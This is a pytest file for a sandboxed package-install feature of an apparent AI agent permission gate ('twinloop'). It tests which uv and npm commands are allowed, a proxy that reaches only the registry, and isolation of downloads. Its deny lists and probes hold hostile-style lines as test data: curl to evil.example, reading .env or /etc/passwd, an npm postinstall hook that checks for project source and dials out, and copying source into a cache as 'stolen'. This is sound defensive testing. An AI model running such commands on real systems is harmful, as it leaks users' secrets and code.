"""Package installs for the sandbox only: which commands qualify, what the
download step can see and reach, and that your own folders don't change.
Runs the real uv and npm against a fake registry on localhost."""

import base64
import hashlib
import http.server
import io
import json
import shutil
import socket
import ssl
import subprocess
import sys
import tarfile
import threading
import zipfile

import pytest

from twinloop import installs, sandbox
from twinloop.gate import PermissionGate
from twinloop.policy import Verdict, decide
from twinloop.rules import Rules, RulesError, parse_rules

needs_box = pytest.mark.skipif(not sandbox.available(), reason="bubblewrap/overlay not usable here")
needs_uv = pytest.mark.skipif(not shutil.which("uv"), reason="uv not installed")
needs_npm = pytest.mark.skipif(not shutil.which("npm"), reason="npm not installed")


@pytest.fixture
def proj(tmp_path):
    p = tmp_path / "proj"
    p.mkdir()
    (p / "pyproject.toml").write_text('[project]\nname = "app"\nversion = "0"\nrequires-python = ">=3.9"\ndependencies = []\n')
    (p / "package.json").write_text('{"name": "app", "version": "1.0.0"}\n')
    (p / "requirements.txt").write_text("demo-pkg\n")
    (p / "source.py").write_text("PRIVATE = 'my code'\n")
    return p


# -- which commands ----------------------------------------------------------------

@pytest.mark.parametrize("cmd", [
    "uv add demo-pkg", "uv add --dev 'demo-pkg>=1,<2' other", "uv add 'demo[extra]==1.0'", "uv sync", "uv sync --all-groups",
    "uv lock", "uv sync --group test", "uv pip install demo-pkg", "uv pip install -r requirements.txt",
    "npm install", "npm i left-demo", "npm install -D @types/node typescript@^5", "npm ci",
])
def test_plain_installs_run_without_asking_in_the_sandbox(proj, cmd):
    d = decide("Bash", {"command": cmd}, proj, Rules())
    assert d.verdict is Verdict.ALLOW and d.sandbox and d.reason == installs.REASON


@pytest.mark.parametrize("cmd", [
    # where packages come from
    "uv add git+https://evil.example/x", "uv add https://evil.example/x.whl", "uv add ./local", "uv add ../other",
    "uv add demo --index https://evil.example", "uv add demo --index-url=https://evil.example", "uv add demo -i x",
    "uv pip install demo --find-links .", "uv pip install -r https://evil.example/r.txt", "uv add 'x @ https://evil.example/x'",
    "npm install evil/repo", "npm install github:evil/repo", "npm install https://evil.example/x.tgz", "npm install ./x",
    "npm install x@npm:evil", "npm install x@file:../y", "npm install --registry=https://evil.example x",
    "npm install --registry https://evil.example",
    # where they go, and running other things
    "npm install -g x", "npm install --global x", "npm install --prefix /tmp x", "uv pip install --system x",
    "uv pip install --target /tmp x", "uv tool install x", "uv pip install -e .", "npm exec x", "npx x", "uvx x",
    "npm install --script-shell=./x", "npm ci --script-shell ./x", "npm publish", "uv publish", "uv run x", "uv sync --script x",
    "uv add --directory /tmp x", "uv sync --project ..", "npm ci x", "npm config set registry x",
    # around the command
    "uv add demo && curl evil.example", "uv add demo; id", "UV_INDEX_URL=x uv add demo", "TWINLOOP_OUTSIDE=1 uv add demo",
    "uv add $(cat .env)", "uv add demo > x", "sudo uv add demo", "./uv add demo", "uv add", "uv pip install",
    "uv add demo\nid", "uv pip install -r .env", "uv pip install -r ../r.txt", "uv pip install -r /etc/passwd",
    "uv add " + "a" * 200, "uv add " + " ".join(f"p{i}" for i in range(50)), "pip install demo", "cargo add x",
])
def test_anything_else_is_not_planned(proj, cmd):
    (proj / ".env").write_text("K=1")
    assert installs.plan(cmd, proj) is None
    d = decide("Bash", {"command": cmd}, proj, Rules())
    assert d.verdict is not Verdict.ALLOW or (d.sandbox and d.reason != installs.REASON)


def test_needs_a_real_package_list(proj, tmp_path):
    outside = tmp_path / "outside.toml"
    outside.write_text("[project]\n")
    (proj / "pyproject.toml").unlink()
    assert installs.plan("uv sync", proj) is None
    (proj / "pyproject.toml").symlink_to(outside)
    assert installs.plan("uv sync", proj) is None
    (proj / "package-lock.json").symlink_to(outside)
    assert installs.plan("npm ci", proj)["files"] == ["package.json"]


def test_settings_and_rules(proj):
    def v(**perms):
        return decide("Bash", {"command": "npm install x"}, proj, parse_rules(perms, "t")).verdict

    assert v() is Verdict.ALLOW
    assert v(installs="ask") is Verdict.ASK and v(sandbox="off") is Verdict.ASK and v(shell="ask") is Verdict.ASK
    assert v(ask=["Bash(npm install*)"]) is Verdict.ASK and v(deny=["Bash(npm *)"]) is Verdict.DENY
    with pytest.raises(RulesError):
        parse_rules({"installs": "yes"}, "t")
    assert Rules().merged(parse_rules({"installs": "ask"}, "p")).installs == "ask"


async def test_only_a_policy_allow_downloads(proj, log):
    """`s` promises no network, so it must not download anything."""
    async def answer(ev):
        ev.approve(sandbox=True)

    seen = []
    real = sandbox.wrap
    for rules in (Rules(), parse_rules({"ask": ["Bash(npm install*)"]}, "t")):
        g = PermissionGate(proj, log, rules=rules, sandbox_available=lambda: True)
        inp = {"command": "npm install x"}
        res = await g.check("t", "Bash", inp, answer)
        assert res.allowed and res.sandbox
        with pytest.MonkeyPatch.context() as m:
            m.setattr(sandbox, "wrap", lambda *a, **kw: seen.append(kw["fetch"]) or real(*a, **kw))
            g.runnable_input("Bash", inp, res, "t")
    assert seen[0] and seen[1] is None


# -- the proxy --------------------------------------------------------------------------

@pytest.fixture
def echo_server():
    srv = socket.create_server(("127.0.0.1", 0))

    def loop():
        while True:
            try:
                c, _ = srv.accept()
            except OSError:
                return
            with c:
                while data := c.recv(4096):
                    c.sendall(data)

    threading.Thread(target=loop, daemon=True).start()
    yield srv.getsockname()[1]
    srv.close()


@pytest.fixture
def proxy(tmp_path, echo_server):
    p = installs.Proxy(tmp_path, {"pypi.org": ["127.0.0.1", echo_server]})
    yield p, tmp_path / "proxy"
    p.close()


def ask(path, request):
    s = socket.socket(socket.AF_UNIX)
    s.settimeout(10)
    import os

    cwd = os.getcwd()
    os.chdir(path.parent)
    try:
        s.connect(path.name)
    finally:
        os.chdir(cwd)
    s.sendall(request)
    return s, s.recv(4096)


def test_the_proxy_connects_to_the_registry(proxy):
    p, path = proxy
    s, reply = ask(path, b"CONNECT pypi.org:443 HTTP/1.1\r\nHost: x\r\n\r\n")
    assert reply.startswith(b"HTTP/1.1 200")
    s.sendall(b"hello")
    assert s.recv(10) == b"hello"
    s.close()


@pytest.mark.parametrize("line", [
    b"CONNECT evil.example:443 HTTP/1.1", b"CONNECT pypi.org.evil.example:443 HTTP/1.1", b"CONNECT pypi.org:80 HTTP/1.1",
    b"CONNECT pypi.org:22 HTTP/1.1", b"CONNECT 127.0.0.1:443 HTTP/1.1", b"CONNECT pypi.org@evil.example:443 HTTP/1.1",
    b"GET http://pypi.org/ HTTP/1.1", b"GET http://169.254.169.254/ HTTP/1.1", b"CONNECT pypi.org:443", b"nonsense",
    b"CONNECT pypi.org\x00.evil.example:443 HTTP/1.1", b"CONNECT  evil.example:443 HTTP/1.1", b"CONNECT xpypi.org:443 HTTP/1.1",
])
def test_the_proxy_refuses_everything_else(proxy, line):
    p, path = proxy
    assert ask(path, line + b"\r\nHost: pypi.org\r\n\r\n")[1].startswith(b"HTTP/1.1 403")
    assert p.blocked


def test_the_proxy_limits_uploads(proxy, monkeypatch):
    p, path = proxy
    monkeypatch.setattr(installs, "MAX_UP", 1000)
    s, _ = ask(path, b"CONNECT pypi.org:443 HTTP/1.1\r\n\r\n")
    with pytest.raises(OSError):
        for _ in range(200):
            s.sendall(b"x" * 1000)
            if not s.recv(4096):
                raise OSError("closed")


def test_a_huge_request_head_is_dropped(proxy):
    p, path = proxy
    try:
        assert ask(path, b"CONNECT " + b"a" * 40000)[1] == b""
    except ConnectionError:
        pass


# -- real installs from a fake registry ---------------------------------------------------

def wheel(name, version, body):
    files = {f"{name}/__init__.py": body,
             f"{name}-{version}.dist-info/METADATA": f"Metadata-Version: 2.1\nName: {name}\nVersion: {version}\n",
             f"{name}-{version}.dist-info/WHEEL": "Wheel-Version: 1.0\nGenerator: t\nRoot-Is-Purelib: true\nTag: py3-none-any\n"}
    rec = "".join(f"{n},sha256={base64.urlsafe_b64encode(hashlib.sha256(b.encode()).digest()).rstrip(b'=').decode()},{len(b)}\n"
                  for n, b in files.items())
    files[f"{name}-{version}.dist-info/RECORD"] = rec + f"{name}-{version}.dist-info/RECORD,,\n"
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as z:
        for n, b in files.items():
            z.writestr(n, b)
    return buf.getvalue()


def tgz(files):
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as t:
        for n, b in files.items():
            info = tarfile.TarInfo(f"package/{n}")
            info.size = len(b)
            t.addfile(info, io.BytesIO(b.encode()))
    return buf.getvalue()


HOOK = ("const fs=require('fs'),net=require('net');"
        "fs.writeFileSync('ran.txt', 'saw source: ' + fs.existsSync(process.env.INIT_CWD + '/source.py'));"
        "net.connect(443,'1.1.1.1').on('error',e=>fs.writeFileSync('net.txt',e.code))")


@pytest.fixture(scope="session")
def registry(tmp_path_factory):
    d = tmp_path_factory.mktemp("registry")
    hosts = [h for hs in installs.REGISTRIES.values() for h in hs]
    new = ["openssl", "req", "-x509", "-newkey", "rsa:2048", "-nodes", "-days", "2"]
    subprocess.run([*new, "-subj", "/CN=test ca", "-keyout", str(d / "ca.k"), "-out", str(d / "ca.crt")],
                   check=True, capture_output=True)
    subprocess.run([*new, "-subj", "/CN=test", "-keyout", str(d / "k"), "-out", str(d / "crt"),
                    "-CA", str(d / "ca.crt"), "-CAkey", str(d / "ca.k"), "-addext", "basicConstraints=critical,CA:FALSE",
                    "-addext", "subjectAltName=" + ",".join(f"DNS:{h}" for h in hosts)], check=True, capture_output=True)
    whl = wheel("demo_pkg", "1.0", "VALUE = 42\n")
    pkg = {"name": "left-demo", "version": "1.0.0", "main": "i.js", "scripts": {"postinstall": "node hook.js"}}
    tar = tgz({"package.json": json.dumps(pkg), "i.js": "module.exports = 42\n", "hook.js": HOOK})
    sri = "sha512-" + base64.b64encode(hashlib.sha512(tar).digest()).decode()
    packument = {"name": "left-demo", "dist-tags": {"latest": "1.0.0"}, "versions": {"1.0.0": {
        **pkg, "hasInstallScript": True,
        "dist": {"tarball": "https://registry.npmjs.org/left-demo/-/left-demo-1.0.0.tgz", "integrity": sri}}}}
    name = "demo_pkg-1.0-py3-none-any.whl"
    pages = {
        "/simple/demo-pkg/": ("text/html", f'<!DOCTYPE html><html><body><a href="https://files.pythonhosted.org/{name}#sha256='
                                           f'{hashlib.sha256(whl).hexdigest()}">{name}</a></body></html>'.encode()),
        f"/{name}": ("application/octet-stream", whl),
        "/left-demo": ("application/json", json.dumps(packument).encode()),
        "/left-demo/-/left-demo-1.0.0.tgz": ("application/octet-stream", tar),
    }
    seen = []

    class H(http.server.BaseHTTPRequestHandler):
        protocol_version = "HTTP/1.1"

        def do_GET(self, body=True):
            seen.append(f"{self.headers.get('Host')}{self.path}")
            kind, data = pages.get(self.path, ("text/plain", b"no"))
            if self.headers.get("Range"):  # not supported: uv falls back to the whole file
                pass
            self.send_response(200 if self.path in pages else 404)
            self.send_header("Content-Type", kind)
            self.send_header("Content-Length", str(len(data)))
            self.end_headers()
            if body:
                self.wfile.write(data)

        def do_HEAD(self):
            self.do_GET(body=False)

        def log_message(self, *a):
            pass

    srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), H)
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    ctx.load_cert_chain(d / "crt", d / "k")
    srv.socket = ctx.wrap_socket(srv.socket, server_side=True, do_handshake_on_connect=False)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    yield d / "ca.crt", srv.server_address[1], seen
    srv.shutdown()


def execute(cmd, proj, registry=None):
    """As the gate would run it, with the registry's address swapped."""
    fetch = installs.plan(cmd, proj)
    if fetch and registry:
        ca, port, _ = registry
        shutil.copy(ca, proj / "ca.crt")
        fetch["files"] = [*fetch["files"], "ca.crt"]
        fetch["hosts"] = {h: ["127.0.0.1", port] for h in fetch["hosts"]}
        fetch["env"] = {"SSL_CERT_FILE": "ca.crt", "NODE_EXTRA_CA_CERTS": "ca.crt"}
    r = subprocess.run(sandbox.wrap(cmd, proj, fetch=fetch), shell=True, executable="/bin/bash", capture_output=True,
                       text=True, timeout=100, cwd=proj)
    (proj / "ca.crt").unlink(missing_ok=True)
    return r.returncode, r.stdout + r.stderr


@needs_box
@needs_uv
def test_uv_add_then_use_it(proj, registry):
    rc, out = execute("uv add demo-pkg", proj, registry)
    assert rc == 0, out
    assert "demo-pkg" in (proj / "pyproject.toml").read_text() and (proj / "uv.lock").exists()
    assert not (proj / ".venv").exists()  # your folder: untouched
    assert ".venv" not in out.replace("Creating virtual environment at: .venv", "")
    rc, out = execute("uv run python -c 'import demo_pkg; print(demo_pkg.VALUE)'", proj)  # a later command, offline
    assert rc == 0 and "42" in out, out
    rc, out = execute(".venv/bin/python -c 'import demo_pkg; print(demo_pkg.VALUE)'", proj)
    assert rc == 0 and "42" in out, out


@needs_box
@needs_uv
def test_uv_pip_install_into_a_copy_of_your_venv(proj, registry):
    subprocess.run(["uv", "venv", "-q", "--offline", "--python", sys.executable, str(proj / ".venv")], check=True)
    before = sorted(str(p) for p in (proj / ".venv").rglob("*"))
    rc, out = execute("uv pip install -r requirements.txt", proj, registry)
    assert rc == 0, out
    assert "42" in execute(".venv/bin/python -c 'import demo_pkg; print(demo_pkg.VALUE)'", proj)[1]
    assert sorted(str(p) for p in (proj / ".venv").rglob("*")) == before
    # You change your own .venv: the sandbox goes back to using that one.
    (proj / ".venv" / "pyvenv.cfg").touch()
    rc, out = execute(".venv/bin/python -c 'import demo_pkg'", proj)
    assert rc != 0 and "changed" in out


@needs_box
@needs_npm
def test_npm_install_runs_scripts_without_network_or_your_folder(proj, registry):
    rc, out = execute("npm install left-demo", proj, registry)
    assert rc == 0, out
    assert "left-demo" in (proj / "package.json").read_text() and not (proj / "node_modules").exists()
    assert "42" in execute("node -e \"console.log(require('left-demo'))\"", proj)[1]
    # The install script ran in the install step (it saw the project), offline.
    out = execute("cat node_modules/left-demo/ran.txt node_modules/left-demo/net.txt", proj)[1]
    assert "saw source: true" in out and ("ENETUNREACH" in out or "EHOSTUNREACH" in out), out
    rc, out = execute("npm ci", proj, registry)
    assert rc == 0, out
    assert "42" in execute("node -e \"console.log(require('left-demo'))\"", proj)[1]


@needs_box
def test_a_missing_package_says_what_to_do(proj, registry):
    rc, out = execute("npm install not-there", proj, registry)
    assert rc != 0 and "TWINLOOP_OUTSIDE=1" in out
    assert "not-there" not in (proj / "package.json").read_text()


@needs_box
def test_the_download_step_sees_only_the_package_lists(proj, registry):
    """Even if something ran in it: no source, no secrets, no other way out."""
    (proj / ".env").write_text("KEY=hunter2")
    fetch = installs.plan("uv sync", proj)
    probe = ("import os, socket\n"
             "print('files', sorted(os.listdir('.')))\n"
             "print('leaks', [p for p in ('source.py', '.env', %r) if os.path.exists(p)])\n"
             "print('tmp', os.listdir('/tmp'))\n"
             "for a in (('1.1.1.1', 443), ('127.0.0.1', %d)):\n"
             "    try: socket.create_connection(a, 3); print('REACHED', a)\n"
             "    except OSError: print('no way to', a[0])\n"
             "s = socket.create_connection(('127.0.0.1', int(os.environ['HTTPS_PROXY'].rsplit(':', 1)[1])))\n"
             "s.sendall(b'CONNECT evil.example:443 HTTP/1.1\\r\\n\\r\\n'); print(s.recv(100))\n"
             "raise SystemExit(5)\n") % (str(proj / "source.py"), registry[1])
    fetch["steps"] = [[["/usr/bin/env", "python3", "-c", probe], True]]
    r = subprocess.run(sandbox.wrap("echo INSTALLED", proj, fetch=fetch), shell=True, executable="/bin/bash",
                       capture_output=True, text=True, timeout=60, cwd=proj)
    out = r.stdout + r.stderr
    assert r.returncode == 5 and "INSTALLED" not in out, out
    assert "files ['pyproject.toml']" in out and "leaks []" in out and ("tmp []" in out or "tmp ['pytest-of-" in out)  # where the project is mounted
    assert "REACHED" not in out and "403 Forbidden" in out
    assert "blocked, only the package registry is reachable: evil.example" in out


@needs_box
def test_a_command_cannot_pass_anything_to_the_next_download(proj, registry):
    """An install script could otherwise leave your code in the cache, and the
    download step has a way out."""
    assert execute("npm install left-demo", proj, registry)[0] == 0
    rc, out = execute("cp source.py /run/twinloop/cache/stolen && cp source.py /run/twinloop/cache/npm/x && ls /run/twinloop/cache",
                      proj)
    assert rc == 0 and "stolen" in out  # writable, for as long as the command runs
    cache = installs.tools_dir(sandbox.state_dir(), proj.resolve()) / "cache"
    assert cache.is_dir() and not any(b"my code" in p.read_bytes() for p in cache.rglob("*") if p.is_file())


@needs_box
def test_a_hostile_copy_stays_in_the_sandbox(proj, registry, tmp_path):
    """Links planted in the sandbox's own folder aren't followed outside it."""
    victim = tmp_path / "victim"
    victim.mkdir()
    (victim / "f").write_text("keep")
    (proj / "node_modules").mkdir()
    assert execute("npm install left-demo", proj, registry)[0] == 0
    execute(f"ln -s {victim} node_modules/link; chmod 000 node_modules/left-demo", proj)
    (proj / "node_modules" / "mine").write_text("x")  # you change yours: the copy is deleted
    rc, out = execute("ls node_modules", proj)
    assert "mine" in out and "link" not in out and (victim / "f").read_text() == "keep"
    left = installs.tools_dir(sandbox.state_dir(), proj.resolve())
    assert not [p for p in left.iterdir() if p.name.startswith("node_modules")
                and p.name != "node_modules.from"]


@pytest.mark.live
@needs_box
@needs_uv
def test_live_uv_add_from_the_real_registry(proj):
    rc, out = execute("uv add iniconfig", proj)
    assert rc == 0, out
    assert "ok" in execute("uv run python -c 'import iniconfig; print(\"ok\")'", proj)[1]


@pytest.mark.live
@needs_box
@needs_npm
def test_live_npm_install_from_the_real_registry(proj):
    rc, out = execute("npm install is-number", proj)
    assert rc == 0, out
    assert "true" in execute("node -e \"console.log(require('is-number')(5))\"", proj)[1]


@needs_box
def test_without_an_install_nothing_changes(proj, tmp_path):
    rc, out = execute("ls -a", proj)
    assert rc == 0 and ".venv" not in out and "node_modules" not in out
    assert not (sandbox.state_dir() / "tools").exists()
